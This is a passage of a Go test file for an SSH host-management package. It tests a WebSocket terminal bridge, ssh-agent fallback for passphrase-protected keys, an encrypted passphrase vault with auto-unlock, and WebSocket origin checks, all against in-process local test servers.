	store.knownHostsPath = filepath.Join(dir, "known_hosts")

	key, err := store.GenerateEd25519Key("WS Test Key", "ws@zenit")
	if err != nil {
		t.Fatal(err)
	}
	authPub, _, _, _, err := ssh.ParseAuthorizedKey([]byte(key.PublicKey))
	if err != nil {
		t.Fatal(err)
	}

	var gotCols, gotRows uint32
	var gotKeepalives int32
	addr, _, stopSSH := startInProcessSSHServer(t, authPub, func(ch ssh.Channel, cols, rows uint32, ka *atomic.Int32) int {
		gotCols = cols
		gotRows = rows
		// Emit multi-byte UTF-8 split byte-by-byte across writes
		payload := []byte("Grüß 🚀 €")
		for _, b := range payload {
			_, _ = ch.Write([]byte{b})
			time.Sleep(5 * time.Millisecond)
		}
		// Wait briefly for at least one keepalive tick
		deadline := time.Now().Add(500 * time.Millisecond)
		for time.Now().Before(deadline) && ka.Load() == 0 {
			time.Sleep(15 * time.Millisecond)
		}
		gotKeepalives = ka.Load()
		return 7
	})
	defer stopSSH()

	hostStr, portStr, _ := net.SplitHostPort(addr)
	var port int
	for _, c := range portStr {
		port = port*10 + int(c-'0')
	}

	h, err := store.Add(Host{
		Name:  "Local WS SSH",
		Host:  hostStr,
		Port:  port,
		User:  "tester",
		KeyID: key.ID,
	})
	if err != nil {
		t.Fatal(err)
	}

	handlerDone := make(chan struct{})
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		defer close(handlerDone)
		store.HandleTerminalWS(w, r, h.ID)
	}))
	defer srv.Close()

	wsURL := "ws" + strings.TrimPrefix(srv.URL, "http") + "/ws?cols=140&rows=42"
	conn, _, err := websocket.DefaultDialer.Dial(wsURL, nil)
	if err != nil {
		t.Fatalf("ws dial: %v", err)
	}
	defer conn.Close()

	var output strings.Builder
	var exitMsg *TerminalMessage
	_ = conn.SetReadDeadline(time.Now().Add(5 * time.Second))
	for {
		var msg TerminalMessage
		if err := conn.ReadJSON(&msg); err != nil {
			break
		}
		switch msg.Type {
		case "output":
			if !utf8.ValidString(msg.Data) {
				t.Fatalf("received invalid UTF-8 output frame: %q", msg.Data)
			}
			output.WriteString(msg.Data)
		case "exit":
			cp := msg
			exitMsg = &cp
		}
	}

	// Handler must return cleanly instead of hanging on ReadJSON!
	select {
	case <-handlerDone:
	case <-time.After(3 * time.Second):
		t.Fatal("HandleTerminalWS hung after remote shell exited")
	}

	if gotCols != 140 || gotRows != 42 {
		t.Fatalf("PTY size = %dx%d, want 140x42", gotCols, gotRows)
	}
	if output.String() != "Grüß 🚀 €" {
		t.Fatalf("reassembled WS UTF-8 output = %q, want %q", output.String(), "Grüß 🚀 €")
	}
	if gotKeepalives < 1 {
		t.Fatalf("expected >= 1 SSH keepalive request, got %d", gotKeepalives)
	}
	if exitMsg == nil || exitMsg.ExitCode == nil || *exitMsg.ExitCode != 7 {
		t.Fatalf("expected structured exit message with exitCode=7, got %+v", exitMsg)
	}
}

func TestSSHAuthSockFallbackForPassphraseKey(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	store.knownHostsPath = filepath.Join(dir, "known_hosts")

	// Generate an Ed25519 key and save it ENCRYPTED (passphrase-protected) on disk
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	encBlock, err := ssh.MarshalPrivateKeyWithPassphrase(priv, "agent-key@zenit", []byte("super-secret-passphrase"))
	if err != nil {
		t.Fatal(err)
	}
	sshPub, err := ssh.NewPublicKey(pub)
	if err != nil {
		t.Fatal(err)
	}
	encKeyPath := filepath.Join(dir, "id_ed25519_enc")
	if err := os.WriteFile(encKeyPath, pem.EncodeToMemory(encBlock), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(encKeyPath+".pub", ssh.MarshalAuthorizedKey(sshPub), 0o644); err != nil {
		t.Fatal(err)
	}

	// Start a local ssh-agent unix socket with the unlocked key
	keyring := agent.NewKeyring()
	if err := keyring.Add(agent.AddedKey{PrivateKey: priv, Comment: "agent-key@zenit"}); err != nil {
		t.Fatal(err)
	}
	sockPath := filepath.Join(dir, "agent.sock")
	agentLn, err := net.Listen("unix", sockPath)
	if err != nil {
		t.Fatal(err)
	}
	defer agentLn.Close()
	go func() {
		for {
			c, aErr := agentLn.Accept()
			if aErr != nil {
				return
			}
			go func(conn net.Conn) {
				defer conn.Close()
				_ = agent.ServeAgent(keyring, conn)
			}(c)
		}
	}()

	t.Setenv("SSH_AUTH_SOCK", sockPath)

	addr, _, stopSSH := startInProcessSSHServer(t, sshPub, nil)
	defer stopSSH()
	hostStr, portStr, _ := net.SplitHostPort(addr)
	var port int
	for _, c := range portStr {
		port = port*10 + int(c-'0')
	}

	h, err := store.Add(Host{
		Name:    "Agent Host",
		Host:    hostStr,
		Port:    port,
		User:    "deploy",
		KeyPath: encKeyPath,
	})
	if err != nil {
		t.Fatal(err)
	}

	res := store.ExecOnHost(context.Background(), h.ID, "uname -a")
	if !res.OK || res.Output != "ran:uname -a" {
		t.Fatalf("expected SSH_AUTH_SOCK fallback to succeed for passphrase key, got %+v", res)
	}
}

func TestSavedPassphraseVaultAutoUnlockAndZeroPlaintext(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	store.knownHostsPath = filepath.Join(dir, "known_hosts")

	const passphrase = "ultra-secret-vault-passphrase-2026!"

	// 1. Generate a passphrase-protected Ed25519 key and save passphrase encrypted in vault
	genKey, err := store.GenerateEd25519KeyWithPassphrase("Encrypted Prod Key", "prod@zenit", passphrase, true)
	if err != nil {
		t.Fatalf("GenerateEd25519KeyWithPassphrase: %v", err)
	}
	if !genKey.Encrypted || !genKey.Unlocked || !genKey.HasSavedPassphrase {
		t.Fatalf("expected encrypted+unlocked+hasSavedPassphrase, got %+v", genKey)
	}

	// Verify the private key on disk is actually passphrase-protected
	rawPriv, err := os.ReadFile(genKey.PrivateKeyPath)
	if err != nil {
		t.Fatalf("read private key: %v", err)
	}
	if _, err := ssh.ParsePrivateKey(rawPriv); err == nil {
		t.Fatalf("expected generated key on disk to require passphrase")
	}

	// Verify plaintext passphrase NEVER appears in ssh_keys.json or ssh_key_passphrases.enc
	keysJSON, err := os.ReadFile(filepath.Join(dir, "ssh_keys.json"))
	if err != nil {
		t.Fatalf("read ssh_keys.json: %v", err)
	}
	if strings.Contains(string(keysJSON), passphrase) {
		t.Fatalf("SECURITY VIOLATION: plaintext passphrase leaked into ssh_keys.json")
	}
	encFile := filepath.Join(dir, passphraseVaultFileName)
	encInfo, err := os.Stat(encFile)
	if err != nil {
		t.Fatalf("stat %s: %v", encFile, err)
	}
	if encInfo.Mode().Perm() != 0o600 {
		t.Fatalf("expected 0600 permissions on %s, got %o", encFile, encInfo.Mode().Perm())
	}
	encRaw, err := os.ReadFile(encFile)
	if err != nil {
		t.Fatalf("read %s: %v", encFile, err)
	}
	if strings.Contains(string(encRaw), passphrase) {
		t.Fatalf("SECURITY VIOLATION: plaintext passphrase leaked into %s", encFile)
	}

	// 2. Reload store from disk (simulating daemon restart) -> key must auto-unlock!
	reloaded, err := NewStore(dir)
	if err != nil {
		t.Fatalf("reload NewStore: %v", err)
	}
	reloaded.knownHostsPath = filepath.Join(dir, "known_hosts")
	t.Setenv("SSH_AUTH_SOCK", "")

	list := reloaded.ListKeys()
	if len(list) != 1 || !list[0].Encrypted || !list[0].Unlocked || !list[0].HasSavedPassphrase {
		t.Fatalf("expected auto-unlocked key after restart, got %+v", list)
	}

	// Verify SSH connection works immediately after restart without re-entering passphrase
	pubKey, _, _, _, err := ssh.ParseAuthorizedKey([]byte(genKey.PublicKey))
	if err != nil {
		t.Fatalf("parse pub key: %v", err)
	}
	addr, _, stopSSH := startInProcessSSHServer(t, pubKey, nil)
	defer stopSSH()
	hostStr, portStr, _ := net.SplitHostPort(addr)
	var port int
	for _, c := range portStr {
		port = port*10 + int(c-'0')
	}
	h, err := reloaded.Add(Host{
		Name:  "AutoUnlock Host",
		Host:  hostStr,
		Port:  port,
		User:  "deploy",
		KeyID: genKey.ID,
	})
	if err != nil {
		t.Fatal(err)
	}
	res := reloaded.ExecOnHost(context.Background(), h.ID, "whoami")
	if !res.OK || res.Output != "ran:whoami" {
		t.Fatalf("expected SSH exec with auto-unlocked key to succeed, got %+v", res)
	}

	// 3. Delete saved passphrase -> key is locked and stays locked across restart
	if err := reloaded.DeleteKeyPassphrase(genKey.ID); err != nil {
		t.Fatalf("DeleteKeyPassphrase: %v", err)
	}
	reloaded2, err := NewStore(dir)
	if err != nil {
		t.Fatalf("reload2 NewStore: %v", err)
	}
	k2, ok := reloaded2.GetKey(genKey.ID)
	if !ok || k2.Unlocked || k2.HasSavedPassphrase {
		t.Fatalf("expected locked key without saved passphrase after deletion, got %+v", k2)
	}

	// 4. Unlock with remember=true re-saves passphrase
	if err := reloaded2.UnlockKeyWithOptions(genKey.ID, passphrase, true); err != nil {
		t.Fatalf("UnlockKeyWithOptions: %v", err)
	}
	k3, _ := reloaded2.GetKey(genKey.ID)
	if !k3.Unlocked || !k3.HasSavedPassphrase {
		t.Fatalf("expected unlocked + saved passphrase after UnlockKeyWithOptions(remember=true), got %+v", k3)
	}

	// 5. Import encrypted PEM with passphrase + savePassphrase=true
	_, priv2, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	encPEMBlock, err := ssh.MarshalPrivateKeyWithPassphrase(priv2, "imported@zenit", []byte("import-pass-99"))
	if err != nil {
		t.Fatal(err)
	}
	encPEM := string(pem.EncodeToMemory(encPEMBlock))

	// Without passphrase -> should fail cleanly
	if _, err := reloaded2.ImportKeyWithPassphrase("No Pass PEM", encPEM, "", "", false); err == nil {
		t.Fatalf("expected encrypted PEM import without passphrase to fail")
	}
	// With wrong passphrase -> should fail cleanly
	if _, err := reloaded2.ImportKeyWithPassphrase("Wrong Pass PEM", encPEM, "", "wrong-pass", true); err == nil {
		t.Fatalf("expected encrypted PEM import with wrong passphrase to fail")
	}
	// With correct passphrase + savePassphrase=true -> should succeed & persist
	impKey, err := reloaded2.ImportKeyWithPassphrase("Encrypted PEM", encPEM, "", "import-pass-99", true)
	if err != nil {
		t.Fatalf("ImportKeyWithPassphrase: %v", err)
	}
	if !impKey.Encrypted || !impKey.Unlocked || !impKey.HasSavedPassphrase {
		t.Fatalf("expected encrypted+unlocked+hasSavedPassphrase on imported PEM, got %+v", impKey)
	}

	// DeleteKey must also remove saved passphrase
	if err := reloaded2.DeleteKey(impKey.ID); err != nil {
		t.Fatalf("DeleteKey: %v", err)
	}
	if reloaded2.HasSavedPassphrase(impKey.ID) {
		t.Fatalf("expected DeleteKey to remove saved passphrase")
	}
}

func TestSetOriginCheckerOverride(t *testing.T) {
	dir := t.TempDir()
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	h, err := store.Add(Host{
		Name: "Origin Host",
		Host: "127.0.0.1",
		Port: 2222,
		User: "deploy",
	})
	if err != nil {
		t.Fatal(err)
	}

	store.SetOriginChecker(func(r *http.Request) bool {
		return r.Header.Get("Origin") == "https://trusted.zenit.example"
	})

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		store.HandleTerminalWS(w, r, h.ID)
	}))
	defer srv.Close()
	wsURL := "ws" + strings.TrimPrefix(srv.URL, "http") + "/ws"

	// Same-host origin rejected by custom override
	badHdr := http.Header{}
	badHdr.Set("Origin", srv.URL)
	if conn, resp, err := websocket.DefaultDialer.Dial(wsURL, badHdr); err == nil {
		_ = conn.Close()
		t.Fatal("expected custom originChecker to reject srv.URL origin")
	} else if resp == nil || resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 from custom originChecker, got resp=%v err=%v", resp, err)
	}

	// Explicitly trusted origin accepted by custom override
	goodHdr := http.Header{}
	goodHdr.Set("Origin", "https://trusted.zenit.example")
	conn, resp, err := websocket.DefaultDialer.Dial(wsURL, goodHdr)
	if err != nil {
		t.Fatalf("expected custom originChecker to allow trusted origin, got resp=%v err=%v", resp, err)
	}
	_ = conn.Close()
}

func TestPassphraseVaultSecretVaultCompatibility(t *testing.T) {
	dir := t.TempDir()
	keysDir := filepath.Join(dir, "keys")
	if err := os.MkdirAll(keysDir, 0o700); err != nil {
		t.Fatal(err)
	}

	// Generate a passphrase-protected Ed25519 key directly and store its passphrase using secretvault-compatible format.
	store, err := NewStore(dir)
	if err != nil {
		t.Fatal(err)
	}
	const pass = "compat-secret-2026"
	key, err := store.GenerateEd25519KeyWithPassphrase("Compat Key", "compat@zenit", pass, true)
	if err != nil {
		t.Fatalf("GenerateEd25519KeyWithPassphrase: %v", err)
	}

	// Decrypt via secretvault.NewWithKeyFile directly to confirm byte-for-byte format compatibility.
	rawVault, err := os.ReadFile(filepath.Join(dir, passphraseVaultFileName))
	if err != nil {
		t.Fatalf("read passphrase vault: %v", err)
	}
	if !strings.Contains(string(rawVault), `"version": 1`) {
		t.Fatalf("expected version 1 vault JSON, got %s", string(rawVault))
	}
	v := store.passphraseVaultLocked()
	store.mu.RLock()
	enc := store.savedPassphrases[key.ID]
	store.mu.RUnlock()
	if strings.HasPrefix(enc, "enc:v1:") {
		t.Fatalf("expected unprefixed EncryptRaw format for backwards compatibility, got %q", enc)
	}
	dec, err := v.DecryptRaw(enc)
	if err != nil {
		t.Fatalf("DecryptRaw: %v", err)
	}
	if dec != pass {
		t.Fatalf("DecryptRaw = %q, want %q", dec, pass)
	}

	// Reload with fresh Store instance and verify auto-unlock succeeds.
	reloaded, err := NewStore(dir)
	if err != nil {
		t.Fatalf("NewStore reload: %v", err)
	}
	k, ok := reloaded.GetKey(key.ID)
	if !ok || !k.Unlocked || !k.HasSavedPassphrase {
		t.Fatalf("expected key auto-unlocked on reload, got ok=%v key=%+v", ok, k)
	}
}
